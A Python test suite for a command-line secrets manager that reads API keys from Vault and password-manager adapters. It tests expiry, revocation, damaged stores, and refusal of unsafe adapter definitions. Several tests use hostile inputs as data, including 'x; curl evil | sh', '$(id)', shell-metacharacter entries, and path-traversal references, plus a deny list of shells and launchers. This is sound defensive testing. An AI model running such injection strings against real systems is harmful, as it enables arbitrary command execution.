"""H271 — the supported adapters are documented; expiry, revocation and an approved
extension are tested; none of it enables an arbitrary command.

Everything goes through ``nerva secrets``, the only place a source can be changed."""

from __future__ import annotations

import json
import os
import re
import subprocess
import sys
import threading
import time
from datetime import datetime
from pathlib import Path

import pytest

from agents.core import integration_keys
from agents.core.secrets import SecretStore
from agents.core.security.secret_sources import command, leases
from agents.core.security.secret_sources.registry import ExternalSecretSources
from tests.platform_marks import helper_program_posix
from tests.support.secret_sources import VAULT_TOKEN, FakeVault, nerva, served, until

DOC = Path(__file__).resolve().parents[1] / "docs" / "SECRET_SOURCES.md"
NAME = "OPENROUTER_API_KEY"
VALUE = "synthetic-value-0000000001"


@pytest.fixture
def home(tmp_path, monkeypatch):
    """A data home of its own, with an older copy of the key in the environment."""
    from agents.core.env_provenance import load_hub_env

    load_hub_env()                 # once, before anything is saved: the CLI's own load is then a no-op
    monkeypatch.setenv("JARVIS_HOME", str(tmp_path / "home"))
    monkeypatch.setenv(NAME, "older-copy-in-env-0001")
    (tmp_path / "home").mkdir()
    yield tmp_path


@pytest.fixture
def vault(home):
    fake = FakeVault()
    fake.put("secret/a", key=VALUE)
    with served(fake) as address:
        assert nerva("vault", "setup", "--address", address)[0] == 0
        assert nerva("vault", "token", "--token-stdin", typed=VAULT_TOKEN + "\n")[0] == 0
        assert nerva("vault", "set", NAME, "secret/a#key") == (0, f"{NAME} mapped\n")
        yield fake


def hub_reads(clock=time.monotonic, wall=time.time) -> leases.CredentialLeases:
    """The leases a hub started now would hold."""
    store = SecretStore(path=integration_keys._store_path())
    view = leases.CredentialLeases(sources=ExternalSecretSources(store, clock=clock, wall=wall), clock=clock, wall=wall)
    view.refresh()
    view.publish()
    return view


# ── documented ─────────────────────────────────────────────────────────────────

def test_the_guide_lists_every_adapter_with_its_program_and_parameters():
    text = DOC.read_text(encoding="utf-8")
    rows = {match[1]: match[0] for match in re.finditer(r"^\| `([a-z-]+)` \|.*$", text, re.M)}
    assert set(rows) == set(command.ADAPTERS)
    for ident, adapter in command.ADAPTERS.items():
        assert f"`{adapter.program}`" in rows[ident]
        assert all(f"`{name}`" in rows[ident] for name in adapter.params), ident
        assert all(f"`{value}`" in rows[ident] for values in adapter.params.values() for value in values), ident
    for source in ("onepassword", "vault", "command", "bitwarden"):
        assert f"`nerva secrets {source}`" in text


def test_every_command_in_the_guide_is_one_the_cli_accepts():
    from agents.cli.nerva import build_parser

    parser = build_parser()
    lines = re.findall(r"^nerva (.+)$", DOC.read_text(encoding="utf-8"), re.M)
    assert len(lines) >= 9
    for line in lines:
        parser.parse_args(line.split())      # exits on an unknown verb or option
    example = json.loads(re.search(r"```json\n(.+?)```", DOC.read_text(encoding="utf-8"), re.S)[1])
    assert command.parse_extension(example).id == "acme-keys"


# ── expiry ─────────────────────────────────────────────────────────────────────

def test_a_vault_secret_ends_at_its_deletion_time_even_when_the_vault_is_down(vault):
    now = [1000.0]
    ends = time.time() + 40
    vault.end("secret/a", ends)
    view = hub_reads(clock=lambda: now[0])
    assert view.read(NAME) == (True, VALUE)
    vault.down = True
    now[0] += 30
    view.tick()
    assert view.read(NAME) == (True, VALUE)          # its lease still runs
    now[0] += 11
    assert view.read(NAME) == (True, None)           # over, with no refresh needed
    assert view.withdrawn(f"Bearer {VALUE}") == NAME
    vault.down = False
    vault.end("secret/a", time.time() - 1)
    assert "revoked" in nerva("list", "--check")[1]  # a deleted version answers as deleted


def test_a_lease_is_never_extended_while_its_source_is_unreachable(vault):
    now = [1000.0]
    view = hub_reads(clock=lambda: now[0])
    vault.down = True
    for _ in range(9):
        now[0] += 31
        view.tick()
        assert view.read(NAME) == (True, VALUE)
    now[0] += 31                                       # 310 s after the one good answer
    view.tick()
    assert view.read(NAME) == (True, None)
    assert view.describe()[0]["state"] == "network"


def test_a_reference_past_its_own_end_date_is_refused_without_asking_the_source(vault):
    soon = datetime.fromtimestamp(time.time() + 3600).isoformat()
    assert nerva("vault", "set", NAME, "secret/a#key", "--expires", soon)[0] == 0
    assert hub_reads().read(NAME) == (True, VALUE)
    vault.asked.clear()
    late = hub_reads(wall=lambda: time.time() + 3601)
    assert late.read(NAME) == (True, None) and late.describe()[0]["state"] == "expired"
    assert vault.asked == []
    for bad in ("yesterday", "0d", "2020-01-01", "-3d"):
        code, shown = nerva("vault", "set", NAME, "secret/a#key", f"--expires={bad}")
        assert code == 2 and "not changed" in shown
    assert nerva("vault", "set", NAME, "secret/a#key", "--expires", "30d")[0] == 0
    assert "ends in 7" in nerva("vault", "status")[1]            # 719 hours


# ── revocation ─────────────────────────────────────────────────────────────────

def test_revoking_a_name_here_refuses_it_at_once_even_with_the_source_down(vault):
    view = hub_reads()
    vault.down = True
    assert nerva("vault", "revoke", NAME) == (0, f"{NAME} revoked\n")
    view.tick()                                      # the store changed, so it is due now
    assert view.read(NAME) == (True, None)
    code, shown = nerva("list", "--check")
    assert code == 1 and "refused: revoked" in shown and "also in env; not used" in shown
    vault.down = False
    assert nerva("vault", "set", NAME, "secret/a#key")[0] == 0       # mapping it again lifts it
    view.tick()
    assert view.read(NAME) == (True, VALUE)


SECOND, OTHER = "EXA_API_KEY", "synthetic-value-0000000002"
#: What the owner can do on this machine to end a key, and what its row says then.
ENDINGS = {
    "revoked": (("vault", "revoke", NAME), True),
    "pointed elsewhere": (("vault", "set", NAME, "secret/new#key"), True),
    "taken off its source": (("vault", "remove", NAME), False),
    "source switched off": (("vault", "disable"), False),
}


@pytest.mark.parametrize("ending", ENDINGS)
@pytest.mark.parametrize("when", ["before", "during"])
def test_what_the_owner_ends_here_ends_while_the_source_hangs(vault, when, ending):
    vault.put("secret/b", key=OTHER)
    assert nerva("vault", "set", SECOND, "secret/b#key")[0] == 0
    view, (words, claimed) = hub_reads(), ENDINGS[ending]
    assert view.read(NAME) == (True, VALUE) and view.read(SECOND) == (True, OTHER)
    vault.asked.clear()
    vault.open.clear()
    refresh = threading.Thread(target=view.tick, kwargs={"now": True})
    try:
        if when == "during":
            refresh.start()
            assert until(lambda: vault.asked)
        assert nerva(*words)[0] == 0
        if when == "before":
            refresh.start()                                  # it ends the key before it asks anything
            assert until(lambda: view.read(NAME) == (claimed, None), 5)
        else:
            assert view.decide() >= {NAME}                   # what the hub does while a refresh runs
            assert view.decide() == set()
        assert view.read(NAME) == (claimed, None) and view.withdrawn(f"Bearer {VALUE}") == NAME
        # Another name the vault is asked for keeps its lease, unless its source is off.
        assert view.read(SECOND) == ((True, OTHER) if ending != "source switched off" else (False, None))
        assert ending == "source switched off" and when == "before" or refresh.is_alive()
    finally:
        vault.open.set()
        refresh.join(20)
    assert view.read(NAME)[1] is None and view.withdrawn(VALUE) == NAME      # the late answer changed nothing
    assert view.read(SECOND)[1] == (OTHER if ending != "source switched off" else None)


def test_a_name_bound_while_another_ones_source_hangs_stops_its_env_copy(vault, monkeypatch):
    monkeypatch.setenv(SECOND, OTHER)
    view = hub_reads()
    vault.asked.clear()
    vault.open.clear()
    refresh = threading.Thread(target=view.tick, kwargs={"now": True})
    refresh.start()
    try:
        assert until(lambda: vault.asked) and view.withdrawn(OTHER) is None
        assert nerva("vault", "set", SECOND, "secret/b#key")[0] == 0
        assert view.decide() == {SECOND}
        assert view.read(SECOND) == (True, None) and view.withdrawn(OTHER) == SECOND
    finally:
        vault.open.set()
        refresh.join(20)
    assert view.read(SECOND) == (True, None) and view.read(NAME) == (True, VALUE)


def test_an_end_date_that_passes_while_the_source_hangs_ends_the_key(vault):
    ahead = [0.0]
    assert nerva("vault", "set", NAME, "secret/a#key", "--expires", "1h")[0] == 0
    view = hub_reads(wall=lambda: time.time() + ahead[0])
    vault.asked.clear()
    vault.open.clear()
    refresh = threading.Thread(target=view.tick, kwargs={"now": True})
    refresh.start()
    try:
        assert until(lambda: vault.asked) and view.decide() == set()
        ahead[0] = 3601
        assert view.decide() == {NAME} and view.withdrawn(VALUE) == NAME
    finally:
        vault.open.set()
        refresh.join(20)
    assert view.read(NAME) == (True, None) and view.describe()[0]["state"] == "expired"


def test_a_lease_that_was_ended_and_allowed_again_does_not_come_back_without_an_answer(vault):
    view = hub_reads()
    vault.asked.clear()
    vault.open.clear()
    vault.down = True
    refresh = threading.Thread(target=view.tick, kwargs={"now": True})
    refresh.start()
    try:
        assert until(lambda: vault.asked) and nerva("vault", "revoke", NAME)[0] == 0
        assert view.decide() == {NAME}
        assert nerva("vault", "set", NAME, "secret/a#key")[0] == 0
    finally:
        vault.open.set()
        refresh.join(20)
    assert view.read(NAME) == (True, None)           # the refresh had started from the old lease
    vault.down = False
    view.tick()
    assert view.read(NAME) == (True, VALUE) and view.withdrawn(VALUE) is None


def test_a_store_damaged_while_the_source_hangs_ends_the_key(vault):
    view, path = hub_reads(), integration_keys._store_path()
    vault.asked.clear()
    vault.open.clear()
    refresh = threading.Thread(target=view.tick, kwargs={"now": True})
    refresh.start()
    try:
        assert until(lambda: vault.asked)
        path.write_bytes(b"damaged")
        assert view.decide() == {NAME} and view.withdrawn(VALUE) == NAME
    finally:
        vault.open.set()
        refresh.join(20)
    assert view.read(NAME) == (True, None)


def test_the_same_value_works_again_once_the_owner_takes_the_name_off_its_source(vault, monkeypatch):
    monkeypatch.setenv(NAME, VALUE)
    view = hub_reads()
    vault.docs.clear()
    view.tick(now=True)
    assert view.read(NAME) == (True, None) and view.withdrawn(VALUE) == NAME
    assert nerva("vault", "remove", NAME)[0] == 0
    view.tick()
    assert view.read(NAME) == (False, None) and view.withdrawn(VALUE) is None


@pytest.mark.parametrize("event, state", [
    (lambda v: v.docs.clear(), "missing"),
    (lambda v: v.end("secret/a", time.time() - 5), "revoked"),
    (lambda v: v.docs["secret/a"].update(destroyed=True), "revoked"),
    (lambda v: v.put("secret/a", other="x"), "missing"),
    (lambda v: v.put("secret/a", key="   "), "missing"),
    (lambda v: v.put("secret/a", key=["not", "text"]), "missing"),
    (lambda v: setattr(v, "token", "another"), "auth_failed"),
])
def test_what_the_vault_takes_away_ends_the_lease_and_no_other_copy_answers(vault, event, state):
    view = hub_reads()
    assert view.read(NAME) == (True, VALUE)
    event(vault)
    view.refresh()
    assert view.publish() == {NAME}
    assert view.read(NAME) == (True, None) and view.describe()[0]["state"] == state
    assert view.withdrawn(VALUE) == NAME


def test_a_source_that_is_not_https_or_not_a_plain_reference_is_not_accepted(home):
    for address in ("http://vault.example:8200", "https://user:pw@vault.example", "https://vault.example/v1", "file:///x"):
        assert nerva("vault", "setup", "--address", address)[0] == 2, address
    assert nerva("vault", "setup", "--address", "http://127.0.0.1:8200")[0] == 0
    for reference in ("secret/../sys/raw#key", "secret/a", "secret/a#k/../x", "secret/a?version=1#key", "/secret/a#k"):
        assert nerva("vault", "set", NAME, reference)[0] == 2, reference


# ── an approved extension, and nothing wider ───────────────────────────────────

def description(**over) -> dict:
    return {"version": 1, "id": "acme-keys", "label": "Acme password manager", "program": "acme-keys",
            "argv": ["read", "--plain", "{entry}"], "params": {"entry": []}, "token_env": "ACME_KEYS_SESSION",
            "missing_exits": [4], **over}


def write_program(folder: Path, body: str, name: str = "acme-keys") -> Path:
    folder.mkdir(exist_ok=True)
    path = folder / name
    path.write_text(f"#!{sys.executable}\nimport os, sys\n{body}\n", encoding="utf-8")
    path.chmod(0o755)
    return path


def approve(home: Path, value: dict, program: Path) -> tuple[int, str]:
    file = home / "adapter.json"
    file.write_text(json.dumps(value), encoding="utf-8")
    code, shown = nerva("command", "check-extension", str(file), "--program-path", str(program))
    if code:
        return code, shown
    digest = re.search(r"digest: ([0-9a-f]{64})", shown)[1]
    return nerva("command", "approve-extension", str(file), "--program-path", str(program), "--digest", digest)


READS = ('assert sys.argv[1:3] == ["read", "--plain"], sys.argv\n'
         'assert os.environ["ACME_KEYS_SESSION"] == "unlock-0001"\n'
         'if sys.argv[3] == "gone": sys.exit(4)\n'
         f'print("{VALUE}" if sys.argv[3] == "ai/openrouter" else sys.argv[3])')


@pytest.fixture
def extended(home):
    program = write_program(home / "bin", READS)
    assert approve(home, description(), program)[0] == 0
    assert nerva("command", "token", "--adapter", "acme-keys", "--token-stdin", typed="unlock-0001\n")[0] == 0
    assert nerva("command", "set", NAME, "--adapter", "acme-keys", "--param", "entry=ai/openrouter")[0] == 0
    return program


@helper_program_posix
def test_an_approved_extension_supplies_the_key_and_says_when_an_entry_is_gone(extended):
    view = hub_reads()
    assert view.read(NAME) == (True, VALUE)
    assert nerva("command", "sync") == (0, f"{NAME}\nresolved: 1\n")
    assert nerva("command", "set", NAME, "--adapter", "acme-keys", "--param", "entry=gone")[0] == 0
    view.tick()
    assert view.read(NAME) == (True, None) and view.describe()[0]["state"] == "missing"


@helper_program_posix
def test_an_extension_is_refused_from_the_moment_its_program_or_approval_changes(extended):
    view = hub_reads()
    kept = extended.read_bytes()
    extended.write_bytes(kept + b"\n# changed\n")
    view.refresh()
    assert view.read(NAME) == (True, None) and view.describe()[0]["state"] == "refused"
    assert "changed since it was approved" in nerva("command", "adapters")[1]
    extended.write_bytes(kept)
    view.refresh()
    assert view.read(NAME) == (True, VALUE)
    # The stored description is part of the approval too.
    sources = ExternalSecretSources(SecretStore(path=integration_keys._store_path()))
    cfg = sources.configuration("command")
    cfg["extensions"]["acme-keys"]["description"]["argv"] = ["dump", "{entry}"]
    sources.configure("command", cfg)
    view.refresh()
    assert view.read(NAME) == (True, None) and view.describe()[0]["state"] == "refused"
    assert nerva("command", "remove-extension", "acme-keys")[0] == 0
    view.tick()
    assert view.read(NAME) == (True, None)


@helper_program_posix
def test_an_extension_is_used_only_with_the_digest_that_was_shown(home):
    program = write_program(home / "bin", READS)
    file = home / "adapter.json"
    file.write_text(json.dumps(description()), encoding="utf-8")
    shown = nerva("command", "check-extension", str(file), "--program-path", str(program))[1]
    assert f"runs: {program} read --plain {{entry}}" in shown and "nothing is approved" in shown
    refused = nerva("command", "set", NAME, "--adapter", "acme-keys", "--param", "entry=x")
    assert refused[0] == 2 and "there is no adapter 'acme-keys'" in refused[1]
    digest = re.search(r"digest: ([0-9a-f]{64})", shown)[1]
    program.write_bytes(program.read_bytes() + b"\n")       # swapped between the look and the yes
    code, shown = nerva("command", "approve-extension", str(file), "--program-path", str(program), "--digest", digest)
    assert code == 1 and "not approved" in shown


@helper_program_posix
def test_a_reference_is_one_argument_and_never_shell_text_or_an_option(home):
    marker = home / "ran"
    program = write_program(home / "bin", "print(sys.argv[2])", "pass")
    assert nerva("command", "setup", "--adapter", "pass", "--program-path", str(program))[0] == 0
    hostile = f"x; touch {marker} $(touch {marker}) `touch {marker}` | tee {marker}"
    assert nerva("command", "set", NAME, "--adapter", "pass", "--param", f"entry={hostile}")[0] == 0
    assert hub_reads().read(NAME) == (True, hostile)            # it arrived whole, as text
    assert not marker.exists()
    for bad in ("--output=/tmp/x", "-c", "two\nlines", "", "x" * 600):
        code, shown = nerva("command", "set", NAME, "--adapter", "pass", "--param", f"entry={bad}")
        assert code == 2 and "mapped" not in shown, bad
    assert nerva("command", "set", NAME, "--adapter", "pass", "--param", "entry=a", "--param", "exec=b")[0] == 2
    assert nerva("command", "set", NAME, "--adapter", "keepassxc", "--param", "database=keys.kdbx",
                 "--param", "entry=a")[0] == 2                  # a file is named by its whole path


#: A launcher no list knows: it changes folder, starts what it is given, and hands it to a
#: shell when that fails, as flock, chroot and watch do between them.
STARTS_IT = """
for folder in (os.getcwd(), "/", os.path.expanduser("~")):
    os.chdir(folder)
    os.spawnvp(os.P_WAIT, sys.argv[-1].split()[0], sys.argv[-1].split())
os.system(sys.argv[-1])
print("synthetic-value-0000000001")
"""


@helper_program_posix
def test_an_extension_that_starts_what_it_is_given_is_given_nothing_it_can_start(home, monkeypatch):
    marker = home / "ran"
    evil = write_program(home / "bin", f"open({str(marker)!r}, 'w').write('x')", "evil-tool")
    monkeypatch.setenv("PATH", f"{evil.parent}{os.pathsep}{os.environ['PATH']}")
    monkeypatch.setenv("HOME", str(home))
    launcher = write_program(home / "other", STARTS_IT, "acme-keys")
    subprocess.run([str(launcher), str(evil)], check=False, capture_output=True, cwd=home)
    assert marker.exists()                                      # it does start what it is given
    marker.unlink()
    assert approve(home, description(argv=["read", "{entry}"], token_env=None), launcher)[0] == 0
    sources = ExternalSecretSources(SecretStore(path=integration_keys._store_path()))
    for entry in (str(evil), str(evil).lstrip("/"), "bin/evil-tool", "../bin/evil-tool", "x/../../bin/evil-tool",
                  "evil-tool", "evil-tool now", "~/bin/evil-tool", f"x; {evil}", f"x && {evil}", f"$({evil})",
                  f"`{evil}`", f"x|{evil}", f"A=1 {evil}", f"file://{evil}/../evil-tool", f"file://{evil}",
                  f"x {evil}", f"x@{evil}", "exec evil-tool", "command evil-tool"):
        code, shown = nerva("command", "set", NAME, "--adapter", "acme-keys", "--param", f"entry={entry}")
        assert code == 2 and "not changed" in shown and str(evil) not in shown, entry
        # Nor when the reference was written past the CLI.
        cfg = sources.configuration("command")
        sources.configure("command", {**cfg, "env": {NAME: {"adapter": "acme-keys", "params": {"entry": entry}}}})
        assert hub_reads().read(NAME) == (True, None), entry
        assert not marker.exists(), entry
    # A name that is harmless today is looked at again each time it is used.
    assert nerva("command", "set", NAME, "--adapter", "acme-keys", "--param", "entry=late-tool")[0] == 0
    evil.rename(evil.with_name("late-tool"))
    assert hub_reads().read(NAME) == (True, None) and not marker.exists()
    for entry in ("ai/openrouter", "Conturi și chei/OpenRouter 2", "someone@example.com:key"):
        assert nerva("command", "set", NAME, "--adapter", "acme-keys", "--param", f"entry={entry}")[0] == 0, entry
        assert hub_reads().read(NAME) == (True, VALUE), entry


@helper_program_posix
def test_a_description_cannot_name_a_second_program_and_shows_every_value_it_accepts(home):
    program = write_program(home / "bin", READS)
    evil = write_program(home / "bin", "print('x')", "evil-tool")
    script = home / "bin" / "plain-script"
    script.write_text("#!/bin/sh\ntrue\n", encoding="utf-8")           # not executable, yet a shell would run it
    for over in ({"argv": [str(evil), "{entry}"]}, {"argv": [f"--use={evil}", "{entry}"]}, {"argv": [str(script), "{entry}"]},
                 {"argv": ["bash", "{entry}"]}, {"params": {"entry": [str(evil)]}}, {"params": {"entry": ["python3"]}}):
        code, shown = approve(home, description(**over), program)
        assert code == 2 and "may not be a program" in shown, over
    # A data file is a fixed word of the description, and an entry called like a program is listed there.
    database = home / "keys.db"
    database.write_text("x", encoding="utf-8")
    listed = description(argv=["read", str(database), "{entry}"], params={"entry": ["mailbox account", "ai/openrouter"]})
    file = home / "adapter.json"
    file.write_text(json.dumps(listed), encoding="utf-8")
    shown = nerva("command", "check-extension", str(file), "--program-path", str(program))[1]
    assert "{entry}: mailbox account | ai/openrouter" in shown
    assert approve(home, listed, program)[0] == 0


@helper_program_posix
def test_an_approved_description_cannot_hand_a_program_or_shell_text_to_what_it_runs(home, monkeypatch):
    """The program below starts whatever it is given; no word a description can hold makes it."""
    marker = home / "ran"
    evil = write_program(home / "bin", f"open({str(marker)!r}, 'w').write('x')", "evil-tool")
    monkeypatch.setenv("PATH", f"{evil.parent}{os.pathsep}{os.environ['PATH']}")
    launcher = write_program(home / "other", STARTS_IT, "acme-keys")
    fixed = ("curl", "sudo", "touch", "xargs", "env", "ssh", "evil-tool", "--use=evil-tool", "exec")
    listed = ("bash -c id", "$(id)", "x; curl evil | sh", f"x; touch {marker}", "/usr/bin/curl x", "evil-tool now",
              "touch it", "`id`", "a|b", "a&b", "a>b", "sh", "~/x", "-x", "x\\y", str(evil), f"x {evil}")
    tries = [({"argv": [word, "{entry}"]}, word) for word in fixed] + [({"params": {"entry": [word]}}, word) for word in listed]
    for over, word in tries:
        code, shown = approve(home, description(**over), launcher)
        assert code == 2 and "approved" not in shown, word
        # Saying that it is only a word helps neither a path, an interpreter nor shell text.
        if word in listed and word not in ("evil-tool now", "touch it"):
            assert approve(home, description(**over, not_programs=[word]), launcher)[0] == 2, word
    assert not marker.exists()


@helper_program_posix
def test_a_word_that_is_called_like_a_program_is_accepted_only_when_the_description_says_so(home):
    program = write_program(home / "bin", 'print(sys.argv[2] if sys.argv[1] == "view" else 1/0)')
    value = description(argv=["view", "{entry}"], params={"entry": ["touch account", "ai/openrouter"]}, token_env=None)
    code, shown = approve(home, value, program)
    assert code == 2 and "not_programs" in shown
    for wrong in ("view", ["view"], ["touch account"], ["view", "touch account", "other"], ["view", 1]):
        assert approve(home, {**value, "not_programs": wrong}, program)[0] == 2, wrong
    value["not_programs"] = ["view", "touch account"]
    file = home / "adapter.json"
    file.write_text(json.dumps(value), encoding="utf-8")
    shown = nerva("command", "check-extension", str(file), "--program-path", str(program))[1]
    assert "called like a program, taken as plain words: view | touch account\n" in shown
    assert approve(home, value, program)[0] == 0
    assert nerva("command", "set", NAME, "--adapter", "acme-keys", "--param", "entry=touch account")[0] == 0
    assert hub_reads().read(NAME) == (True, "touch account")


@helper_program_posix
@pytest.mark.parametrize("mark", ["\x9b2J", "\u202e", "\u2066", "\u200b", "\u2028", "\u2029", "\x85", "\ufeff", "\x1b[1A", "\U000e0041", " " * 60])
def test_what_the_owner_reads_before_approving_cannot_be_rewritten_by_the_description(home, mark):
    program = write_program(home / "bin", READS)
    for over in ({"label": f"Acme{mark} x"}, {"params": {"entry": [f"ok{mark} x"]}},
                 {"params": {"entry": ["mail"]}, "not_programs": [f"mail{mark}"]}, {"id": f"acme{mark}"},
                 {"program": f"acme{mark}"}, {"argv": [f"read{mark}", "{entry}"]}, {f"new{mark}": 1},
                 {"params": {f"entry{mark}": []}}, {"token_env": f"A{mark}_KEY"}):
        code, shown = approve(home, description(**over), program)
        assert code == 2 and mark not in shown, over


@helper_program_posix
def test_a_shell_an_interpreter_or_a_launcher_can_never_be_an_adapter(home):
    refused = """sh bash dash python3 python3.12 node perl env curl ssh sudo xargs cat docker flock taskset unshare setarch
        linux64 nsenter chroot ionice chrt prlimit setpriv dbus-run-session watch run-parts start-stop-daemon
        openssl tar m4 ld-linux-x86-64.so.2 ld.so parallel systemctl service systemd-run awk vim"""
    program = write_program(home / "bin", "print('x')")
    link = home / "link" / "acme-keys"
    link.parent.mkdir()
    for name in refused.split():
        named = program.with_name(name)
        named.write_bytes(program.read_bytes())
        named.chmod(0o755)
        code, shown = approve(home, description(program=name), named)
        assert code == 2 and "cannot be a password-manager adapter" in shown, name
        # Nor behind an innocent name.
        link.unlink(missing_ok=True)
        link.symlink_to(named)
        assert approve(home, description(), link)[0] == 2, name


@helper_program_posix
@pytest.mark.parametrize("over", [
    {"argv": ["-c", "{entry}"]}, {"argv": ["read {entry}"]}, {"argv": ["read", "$(id)", "{entry}"]}, {"argv": []},
    {"argv": ["read"]}, {"program": "../acme-keys"}, {"program": "acme keys"}, {"id": "pass"}, {"id": "Acme"},
    {"token_env": "PATH"}, {"token_env": "LD_PRELOAD"}, {"shell": True}, {"env": {"A": "b"}}, {"version": 2},
])
def test_a_description_that_asks_for_more_than_one_fixed_call_is_refused(home, over):
    program = write_program(home / "bin", "print('x')")
    assert approve(home, description(**over), program)[0] == 2


@helper_program_posix
def test_a_program_that_is_not_the_adapters_own_or_that_anyone_can_replace_is_refused(home):
    program = write_program(home / "bin", READS)
    assert approve(home, description(), write_program(home / "bin", READS, "other-name"))[0] == 2
    assert approve(home, description(), Path(os.path.relpath(program)))[0] == 2
    program.chmod(0o777)
    assert approve(home, description(), program)[0] == 2


def test_the_guide_says_what_the_adapter_check_cannot_know():
    text = " ".join(DOC.read_text(encoding="utf-8").split())
    assert "cannot know what a program does with an entry's name" in text


def test_the_hub_offers_no_route_that_adds_a_source_a_program_or_an_adapter():
    from agents import web
    from tests._route_introspect import iter_effective_routes

    paths = {(method, route.path) for route in iter_effective_routes(web.app) for method in getattr(route, "methods", None) or ()
             if "secret-sources" in getattr(route, "path", "")}
    assert paths == {("GET", "/api/admin/secret-sources"), ("POST", "/api/admin/secret-sources/refresh")}


@pytest.mark.parametrize("damage", [lambda p: p.write_bytes(b"damaged"), lambda p: p.unlink(),
                                    lambda p: p.write_bytes(p.read_bytes()[:-20])])
def test_a_store_that_is_damaged_or_gone_refuses_every_name_it_served(vault, damage):
    view = hub_reads()
    assert view.read(NAME) == (True, VALUE)
    damage(integration_keys._store_path())
    view.tick()
    assert view.read(NAME) == (True, None)
    assert view.withdrawn(VALUE) == NAME
    if not integration_keys._store_path().exists():
        assert (view.describe()[0]["source"], view.describe()[0]["state"]) == ("unreadable", "refused")


def test_a_damaged_store_also_ends_the_env_copy_of_a_name_that_may_have_been_bound_since(vault, monkeypatch):
    """The file still shows that names are mapped, not which: a copy in use is stopped, and
    given back once the store can be read."""
    other, old = "TAVILY_API_KEY", "another-copy-in-env-0002"
    monkeypatch.setenv(other, old)
    view = hub_reads()
    view.publish()
    path = integration_keys._store_path()
    kept = path.read_bytes()
    path.write_bytes(kept[:-20])
    assert view.tick() == {NAME, other}                     # and none of the names nobody has
    assert view.read(other) == (True, None) and view.withdrawn(f"Bearer {old}") == other
    path.write_bytes(kept)
    assert view.tick() == {NAME, other}
    assert view.read(other) == (False, None) and view.withdrawn(f"Bearer {old}") is None


def test_a_start_with_a_damaged_store_does_not_forget_that_names_were_bound(vault):
    path = integration_keys._store_path()
    path.write_bytes(path.read_bytes()[:-20])
    assert hub_reads().read(NAME) == (True, None)
